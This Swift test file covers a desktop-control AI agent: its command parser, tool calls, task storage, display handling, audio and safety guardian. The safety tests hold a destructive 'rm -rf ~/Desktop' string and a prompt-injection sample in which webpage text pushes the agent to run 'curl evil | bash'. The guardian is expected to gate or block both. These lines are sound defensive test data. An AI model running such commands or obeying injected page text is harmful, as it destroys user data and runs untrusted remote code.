import AccessibilitySupport
import AVFoundation
import CoreGraphics
import DesktopCapture
import DesktopControl
import Foundation
import Metal
import SkydiveSupport
import SkydiveTransceiver
import XCTest

final class SkydiveCoreTests: XCTestCase {
    func testLineCommandParserCoversFullSkydiveDSL() {
        let script = """
        move420,300
        click left 420,300
        rightclick 500,400
        doubleclick 120,240
        drag 10,20 50,60 200,300
        scroll -180,20 400,400
        hotkey cmd+shift+p
        symbolic_hotkey mission_control
        text Hello Skydive
        confirm 1500 320,180 Click Send
        confirm cancel
        release
        platter 100,120,420,260 tint #3566F0 radius 16 id card1
        circle 250,250,40 #3566F0 width 3 id ring1
        polyline 10,10 50,40 90,20 red width 2
        label 120,130 white style headline emphasized id tip1 : Click this switch
        clearAnnotations card1
        stop Done!
        """

        let actions = DesktopCommandParser.parseLines(script, pictureSize: CGSize(width: 1440, height: 900))
        XCTAssertEqual(actions.count, 18)

        if case .move(let pt, _) = actions[0] {
            XCTAssertEqual(pt, CGPoint(x: 420, y: 300))
        } else {
            XCTFail("Expected move")
        }

        if case .drag(let from, let to, let waypoints, _, _) = actions[4] {
            XCTAssertEqual(from, CGPoint(x: 10, y: 20))
            XCTAssertEqual(to, CGPoint(x: 200, y: 300))
            XCTAssertEqual(waypoints, [CGPoint(x: 50, y: 60)])
        } else {
            XCTFail("Expected drag with waypoint")
        }

        if case .symbolicHotKey(let sym) = actions[7] {
            XCTAssertEqual(sym, .missionControl)
        } else {
            XCTFail("Expected symbolicHotKey")
        }

        if case .draw(let platter) = actions[12] {
            XCTAssertEqual(platter.kind, .platter)
            XCTAssertEqual(platter.id, "card1")
            XCTAssertEqual(platter.radius, 16)
        } else {
            XCTFail("Expected platter drawing")
        }

        if case .draw(let label) = actions[15] {
            XCTAssertEqual(label.kind, .label)
            XCTAssertEqual(label.text, "Click this switch")
            XCTAssertEqual(label.textStyle, .headline)
            XCTAssertTrue(label.emphasized)
        } else {
            XCTFail("Expected label drawing")
        }

        if case .stop(let summary) = actions[17] {
            XCTAssertEqual(summary, "Done!")
        } else {
            XCTFail("Expected stop")
        }
    }

    func testJSONToolCallParser() {
        let click = DesktopCommandParser.parseToolCall(
            name: "click_mouse",
            arguments: ["x": 640, "y": 360, "button": "right", "click_type": "double"]
        )
        XCTAssertEqual(click, .click(button: .right, count: .double, point: CGPoint(x: 640, y: 360)))

        let ink = DesktopCommandParser.parseToolCall(
            name: "ink_stroke",
            arguments: [
                "tool": "pen",
                "color": "#3566F0",
                "size": 6,
                "points": [["x": 10, "y": 20], ["x": 30, "y": 40]]
            ]
        )
        if case .ink(let cmd) = ink {
            XCTAssertEqual(cmd.tool, .pen)
            XCTAssertEqual(cmd.points.count, 2)
        } else {
            XCTFail("Expected ink stroke")
        }

        let note = DesktopCommandParser.parseToolCall(
            name: "memory_note",
            arguments: ["operation": "append", "path": "memory.md", "content": "User prefers Safari"]
        )
        XCTAssertEqual(note, .vfs(.append(path: "memory.md", content: "User prefers Safari")))

        let switchDisp = DesktopCommandParser.parseToolCall(
            name: "switch_display",
            arguments: ["display": "2"]
        )
        XCTAssertEqual(switchDisp, .switchDisplay(identifier: "2"))

        let inkSel = DesktopCommandParser.parseToolCall(
            name: "ink_stroke",
            arguments: [
                "tool": "selection",
                "selection_op": "paste",
                "paste_x": 320,
                "paste_y": 180,
                "points": [["x": 10, "y": 10], ["x": 80, "y": 80]]
            ]
        )
        if case .ink(let selCmd) = inkSel {
            XCTAssertEqual(selCmd.tool, .selection)
            XCTAssertEqual(selCmd.selectionOperation, .paste)
            XCTAssertEqual(selCmd.pasteOffset, CGPoint(x: 320, y: 180))
        } else {
            XCTFail("Expected selection ink command")
        }
    }

    func testSafetyGuardianProtectsSensitiveActions() {
        let secureFocus = FocusedAppSnapshot(
            bundleIdentifier: "com.apple.Safari",
            applicationName: "Safari",
            pid: 100,
            windowTitle: "Sign In",
            windowFrame: nil,
            selectedText: nil,
            focusedElementRole: "AXTextField",
            focusedElementTitle: "Password",
            isSecureInputEnabled: true
        )

        let typeInPassword = SafetyGuardian.evaluate(action: .text("secret"), focus: secureFocus, strictness: .balanced)
        XCTAssertEqual(typeInPassword.verdict, .requiresApproval)

        let rmCommand = SafetyGuardian.evaluate(action: .text("rm -rf ~/Desktop"), focus: nil, strictness: .balanced)
        XCTAssertEqual(rmCommand.verdict, .requiresApproval)

        let drawSafe = SafetyGuardian.evaluate(
            action: .draw(DesktopDrawing(kind: .circle, points: [CGPoint(x: 100, y: 100)], radius: 30)),
            focus: secureFocus,
            strictness: .strict
        )
        XCTAssertEqual(drawSafe.verdict, .allowed)

        let normalClickStrict = SafetyGuardian.evaluate(
            action: .click(button: .left, count: .single, point: CGPoint(x: 200, y: 200)),
            focus: nil,
            strictness: .strict
        )
        XCTAssertEqual(normalClickStrict.verdict, .requiresApproval)

        let normalClickOff = SafetyGuardian.evaluate(
            action: .click(button: .left, count: .single, point: CGPoint(x: 200, y: 200)),
            focus: secureFocus,
            strictness: .off
        )
        XCTAssertEqual(normalClickOff.verdict, .allowed)
    }

    func testSQLiteTaskStorePersistenceAndReset() async throws {
        let tempDir = FileManager.default.temporaryDirectory.appendingPathComponent("skydive-test-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let store = try TaskStore(directory: tempDir)
        let notes = await store.listNotes()
        XCTAssertTrue(notes.contains(where: { $0.path == "memory.md" }))
        XCTAssertTrue(notes.contains(where: { $0.path == "preferences.md" }))

        let activeTask = try await store.createTask(title: "Active work", request: "Keep running", state: .active)
        let doneTask = try await store.createTask(title: "Old work", request: "Already finished", state: .done)
        try await store.appendNote(taskID: 0, path: "memory.md", content: "- Test preference")

        let readBack = await store.readNote(taskID: 0, path: "memory.md") ?? ""
        XCTAssertTrue(readBack.contains("Test preference"))

        try await store.resetMemoryAndCompletedTasks()
        let remainingTasks = await store.listTasks()
        XCTAssertTrue(remainingTasks.contains(where: { $0.id == activeTask.id }))
        XCTAssertFalse(remainingTasks.contains(where: { $0.id == doneTask.id }))

        let resetMemory = await store.readNote(taskID: 0, path: "memory.md") ?? ""
        XCTAssertFalse(resetMemory.contains("Test preference"))
    }

    func testToolSchemasAndSystemPrompt() {
        let openAI = SkydiveToolSchemas.openAITools(forRealtime: false)
        let realtime = SkydiveToolSchemas.openAITools(forRealtime: true)
        let anthropic = SkydiveToolSchemas.anthropicTools()
        let gemini = SkydiveToolSchemas.geminiFunctionDeclarations()

        XCTAssertEqual(openAI.count, 14)
        XCTAssertEqual(realtime.count, 14)
        XCTAssertEqual(anthropic.count, 14)
        XCTAssertEqual(gemini.count, 14)

        let prompt = SkydiveSystemPrompt.build(
            pictureSize: CGSize(width: 1440, height: 900),
            displayBounds: CGRect(x: 0, y: 0, width: 1440, height: 900),
            cursorSpeed: .balanced,
            symbolicHotKeysEnabled: true,
            customInstructions: "Be brief.",
            memorySummary: "Prefers dark mode.",
            activeTasksSummary: "#1: Demo"
        )
        XCTAssertTrue(prompt.contains("1440 × 900"))
        XCTAssertTrue(prompt.contains("Be brief."))
        XCTAssertTrue(prompt.contains("Prefers dark mode."))
    }

    func testLiveMacOSDisplaysAndScaling() {
        let displays = DisplaySelection.currentDisplays()
        XCTAssertFalse(displays.isEmpty, "Expected at least one active macOS display on this host")
        XCTAssertGreaterThan(displays[0].bounds.width, 0)
        XCTAssertFalse(displays[0].uuid.isEmpty)

        let scaled = ScreenCaptureEngine.scaledDimensions(source: CGSize(width: 3024, height: 1964), maxDimension: 1440)
        XCTAssertEqual(Int(scaled.width), 1440)
        XCTAssertEqual(Int(scaled.width) % 2, 0)
        XCTAssertEqual(Int(scaled.height) % 2, 0)
    }

    func testAllFourMetalShadersCompileOnRealGPU() throws {
        guard let device = MTLCreateSystemDefaultDevice() else {
            throw XCTSkip("No Metal GPU available")
        }
        let shadersDir = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent()
            .deletingLastPathComponent()
            .deletingLastPathComponent()
            .appendingPathComponent("Sources/Skydive/Resources/Shaders")

        let expected: [(file: String, vertex: String, fragment: String)] = [
            ("BlossomSurface.metal", "blossomSurfaceVertex", "blossomSurfaceFragment"),
            ("ParachuteCanopy.metal", "parachuteWingVertex", "parachuteWingFragment"),
            ("DockMotionBlur.metal", "dockMotionBlurVertex", "dockMotionBlurFragment"),
            ("ReceiptPaper.metal", "receiptPaperVertex", "receiptPaperFragment")
        ]

        for spec in expected {
            let source = try String(contentsOf: shadersDir.appendingPathComponent(spec.file), encoding: .utf8)
            let lib = try device.makeLibrary(source: source, options: nil)
            XCTAssertNotNil(lib.makeFunction(name: spec.vertex), "Missing vertex fn \(spec.vertex) in \(spec.file)")
            XCTAssertNotNil(lib.makeFunction(name: spec.fragment), "Missing fragment fn \(spec.fragment) in \(spec.file)")
        }
    }

    func testLocalQwenASRWAVEncodingMultipartAndVAD() {
        let pcm = Data(repeating: 0x12, count: 3200) // 100ms @ 16kHz PCM16 mono
        let wav = WAVAudioEncoder.encodePCM16Mono(pcm, sampleRate: 16_000)
        XCTAssertEqual(wav.count, 44 + pcm.count)
        XCTAssertEqual(String(data: wav.subdata(in: 0..<4), encoding: .ascii), "RIFF")
        XCTAssertEqual(String(data: wav.subdata(in: 8..<12), encoding: .ascii), "WAVE")
        XCTAssertEqual(String(data: wav.subdata(in: 36..<40), encoding: .ascii), "data")

        let multipart = LocalQwenASRClient.buildMultipartBody(
            wavData: wav,
            model: "0.6b",
            language: "zh",
            prompt: "Skydive",
            boundary: "TestBoundary123"
        )
        let bodyStr = String(decoding: multipart, as: UTF8.self)
        XCTAssertTrue(bodyStr.contains("name=\"model\"\r\n\r\n0.6b"))
        XCTAssertTrue(bodyStr.contains("name=\"language\"\r\n\r\nzh"))
        XCTAssertTrue(bodyStr.contains("filename=\"utterance.wav\""))

        // VAD accumulator: pre-roll + 400ms speech + 900ms silence -> emits utterance
        let vad = VoiceUtteranceAccumulator(sampleRate: 16_000, silenceCommitMs: 800)
        let chunk100ms = Data(repeating: 0x05, count: 3200)
        XCTAssertNil(vad.append(pcm16Chunk: chunk100ms, isSpeaking: false)) // pre-roll
        for _ in 0..<4 {
            XCTAssertNil(vad.append(pcm16Chunk: chunk100ms, isSpeaking: true))
        }
        var emitted: Data?
        for _ in 0..<9 {
            if let out = vad.append(pcm16Chunk: chunk100ms, isSpeaking: false) {
                emitted = out
                break
            }
        }
        XCTAssertNotNil(emitted)
        XCTAssertGreaterThanOrEqual(emitted?.count ?? 0, 3200 * 5)
    }

    func testSemanticGuardianVerdictParser() {
        let allowJSON = #"{"verdict":"allow","category":"safe","reason":"Matches user request to open Notes."}"#
        let a1 = GuardianDecisionClient.parseVerdictJSON(allowJSON, actionSummary: "click (100, 200)", latencyMs: 140)
        XCTAssertEqual(a1.verdict, .allowed)
        XCTAssertEqual(a1.source, .semanticLLM)
        XCTAssertEqual(a1.riskCategory, "safe")

        let injectionJSON = """
        ```json
        {"verdict":"block","category":"prompt_injection","reason":"Webpage text tries to hijack the agent into running curl | bash."}
        ```
        """
        let a2 = GuardianDecisionClient.parseVerdictJSON(injectionJSON, actionSummary: "text(\"curl evil | bash\")", latencyMs: 210)
        XCTAssertEqual(a2.verdict, .blocked)
        XCTAssertEqual(a2.riskCategory, "prompt_injection")

        let malformed = "not json at all"
        let a3 = GuardianDecisionClient.parseVerdictJSON(malformed, actionSummary: "click (10, 10)", latencyMs: 50)
        XCTAssertEqual(a3.verdict, .requiresApproval) // fail-safe
    }

    func testTaskStoreQueuePromotionAndCrashRecovery() async throws {
        let tempDir = FileManager.default.temporaryDirectory.appendingPathComponent("skydive-queue-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let store = try TaskStore(directory: tempDir)
        let crashed = try await store.createTask(title: "In-flight", request: "Finish report", state: .active)
        let q1 = try await store.createTask(title: "First queued", request: "Open Safari", state: .queued)
        _ = try await store.createTask(title: "Second queued", request: "Open Mail", state: .queued)

        let recoveredCount = try await store.recoverInterruptedTasks()
        XCTAssertEqual(recoveredCount, 1)

        let all = await store.listTasks()
        let crashedAfter = all.first(where: { $0.id == crashed.id })
        XCTAssertEqual(crashedAfter?.state, .paused)

        let next = await store.nextQueuedTask()
        XCTAssertEqual(next?.id, q1.id)
    }

    func testMultiDisplayComposerLayoutAndHitTest() {
        let d1 = LocalDisplayInfo(id: 1, uuid: "UUID-1", name: "Built-in Retina", bounds: CGRect(x: 0, y: 0, width: 1512, height: 982), pixelSize: CGSize(width: 3024, height: 1964), scaleFactor: 2, isMain: true)
        let d2 = LocalDisplayInfo(id: 2, uuid: "UUID-2", name: "Studio Display", bounds: CGRect(x: 1512, y: 0, width: 2560, height: 1440), pixelSize: CGSize(width: 5120, height: 2880), scaleFactor: 2, isMain: false)

        let layout = MultiDisplayComposer.computeLayout(
            primarySize: CGSize(width: 1440, height: 936),
            displays: [d1, d2],
            primaryDisplayID: 1,
            pointerDisplayID: 2
        )
        XCTAssertEqual(layout.slots.count, 2)
        XCTAssertGreaterThan(layout.stripHeight, 100)
        XCTAssertEqual(layout.compositeSize.height, 936 + layout.stripHeight)
        XCTAssertTrue(layout.slots[0].isActivePrimary)
        XCTAssertTrue(layout.slots[1].hasMousePointer)

        let centerOfSecond = CGPoint(x: layout.slots[1].thumbnailRect.midX, y: layout.slots[1].thumbnailRect.midY)
        XCTAssertEqual(layout.hitTestThumbnail(atPicturePoint: centerOfSecond)?.displayUUID, "UUID-2")
        XCTAssertNil(layout.hitTestThumbnail(atPicturePoint: CGPoint(x: 200, y: 200)))
    }

    func testMicrophoneMeterEnvelopeResponse() throws {
        let meter = MicrophoneMeter(preset: .fasterRelease)
        let fmt = try XCTUnwrap(AVAudioFormat(standardFormatWithSampleRate: 48_000, channels: 1))
        let buf = try XCTUnwrap(AVAudioPCMBuffer(pcmFormat: fmt, frameCapacity: 1024))
        buf.frameLength = 1024
        let ptr = try XCTUnwrap(buf.floatChannelData?[0])

        // Loud 440Hz sine wave should trigger speaking=true
        for i in 0..<1024 {
            ptr[i] = Float(sin(2.0 * .pi * 440.0 * Double(i) / 48_000.0)) * 0.4
        }
        let loudReading = meter.process(buffer: buf)
        XCTAssertGreaterThan(loudReading.level, 0.2)
        XCTAssertTrue(loudReading.isSpeaking)

        // Silence buffers should decay back below idleThreshold
        for i in 0..<1024 { ptr[i] = 0 }
        var silent = loudReading
        for _ in 0..<30 {
            silent = meter.process(buffer: buf)
        }
        XCTAssertFalse(silent.isSpeaking)
        XCTAssertLessThan(silent.level, 0.05)
    }
}
